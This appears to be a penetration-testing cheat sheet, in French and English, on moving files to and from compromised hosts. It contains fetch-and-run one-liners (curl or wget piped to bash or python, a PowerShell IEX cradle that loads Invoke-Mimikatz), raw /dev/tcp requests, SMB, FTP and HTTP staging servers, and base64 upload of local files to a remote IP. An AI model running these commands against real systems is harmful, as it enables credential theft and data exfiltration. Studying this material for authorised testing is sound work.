# File-transfers

## Encoding & Decoding

### Base64

#### Encoding using PowerShell

```PS
PS C:\> [Convert]::ToBase64String((Get-Content -path "C:\Windows\system32\drivers\etc\hosts" -Encoding byte))
```

#### Encoding using Linux

```bash
$ echo <chaîne_à_décoder> | base64 -d > <fichier_restitué>
```

#### Afficher le checksum du fichier (check hash)

```bash
md5sum hosts 
```

## Linux-specific commands

### Avec `wget`

```bash
wget <adresse_distante_du_fichier> -O <path_du_fichier_téléchargé>
```

#### Fileless execution

```bash
wget -qO- https://raw.githubusercontent.com/juliourena/plaintext/master/Scripts/helloworld.py | python3
```

### Avec `curl`

```bash
curl -o /tmp/LinEnum.sh https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
```

#### Fileless exécution

```bash
curl https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh | bash
```

### Avec `bash`

```bash
exec 3<>/dev/tcp/10.10.10.32/80
```

```bash
echo -e "GET /LinEnum.sh HTTP/1.1\n\n">&3
```

```bash
cat <&3
```

### Avec SCP

```bash
scp plaintext@192.168.49.128:/root/myroot.txt .
```

## Windows-specific commands

### File Download

#### Using Web-Client

```PS
PS C:\> (New-Object Net.WebClient).DownloadFile('<Target File URL>','<Output File Name>')
```

##### Web-Client available methods

| Method | Description |
| ---: | :--- |
| OpenRead | Returns the data from a resource as a Stream |
| OpenReadAsync	| Returns the data from a resource without blocking the calling thread |
| DownloadData | Downloads data from a resource and returns a Byte array |
| DownloadDataAsync | Downloads data from a resource and returns a Byte array without blocking the calling thread |
| DownloadFile | Downloads data from a resource to a local file |
| DownloadFileAsync | Downloads data from a resource to a local file without blocking the calling thread |
| DownloadString | Downloads a String from a resource and returns a String |
| DownloadStringAsync | Downloads a String from a resource without blocking the calling thread |

### File execution

#### Using IEX

```PS
PS C:\> IEX (New-Object Net.WebClient).DownloadString('<address>')
```

#### Using pipeline download-to-IEX

```PS
PS C:\htb> (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/credentials/Invoke-Mimikatz.ps1') | IEX
```

## SMB commands

### Create a SMB server 

```bash
sudo impacket-smbserver share -smb2support /tmp/smbshare
```

### Create a SMB server with user and password

```bash
sudo impacket-smbserver share -smb2support /tmp/smbshare -user test -password *<password>*
```

### Using Python

#### Download SMB server for Python

```bash
sudo pip3 install wsgidav cheroot
```

#### Create SMB server with Python

```bash
sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous
```

### Copy a file from SMB server

```PS
C:\> copy \\*<ip_address>*\*<path_to_file>*
```

### Monter le serveur SMB

```PS
C:\> net use n: \\*<ip_address>*\share /user:*<username>* *<password>*
```

## FTP commands

### Install FTP server

```bash
sudo pip3 install pyftpdlib
```

### Executing the server

```bash
sudo python3 -m pyftpdlib --port 21
```

### Downloading file from FTP server

```PS
PS C:\> (New-Object Net.WebClient).DownloadFile('ftp://*<ip_address>*/*<path_to_file>*', 'C:\*<download_emplacement>*')
```

## Using HTTP

### Install Uploadserver

```bash
$ pip3 install uploadserver
```

### Execute Uploadserver

```bash
python3 -m uploadserver
```

### Upload (from PowerShell)

```PS
PS C:\> Invoke-FileUpload -Uri http://<adresse_IP_du_serveur>:<port_du_serveur>/upload -File <chemin_du_fichier_en_local>
```

### Setup listening port on target

```bash
$ nc -lvnp <port>
```

### Upload base64 string from PowerShell

```PS
PS C:\> $b64 = [System.convert]::ToBase64String((Get-Content -Path '<fichier_à_encrypter>' -Encoding Byte))
PS C:\> Invoke-WebRequest -Uri http://<ip_address>:<address_port>/ -Method POST -Body $b64
```